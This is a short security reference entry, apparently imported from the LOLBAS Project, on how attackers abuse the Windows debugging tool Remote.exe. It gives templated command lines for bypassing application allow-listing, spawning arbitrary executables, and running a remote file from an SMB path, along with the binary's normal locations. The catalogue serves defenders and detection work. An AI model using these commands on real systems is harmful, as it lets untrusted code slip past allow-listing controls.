---
title: "Remote.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, awl-bypass, execute]
---
# Remote.exe

Debugging tool included with Windows Debugging Tools

## How attackers use it
- **AWL Bypass** (T1127): Spawns specified executable as a child process of remote.exe
  `Remote.exe /s {PATH:.exe} anythinghere`
- **Execute** (T1127): Spawns specified executable as a child process of remote.exe
  `Remote.exe /s {PATH:.exe} anythinghere`
- **Execute** (T1127): Run a remote file
  `Remote.exe /s {PATH_SMB:.exe} anythinghere`

## Normal locations
- `C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\remote.exe`
- `C:\Program Files (x86)\Windows Kits\10\Debuggers\x86\remote.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
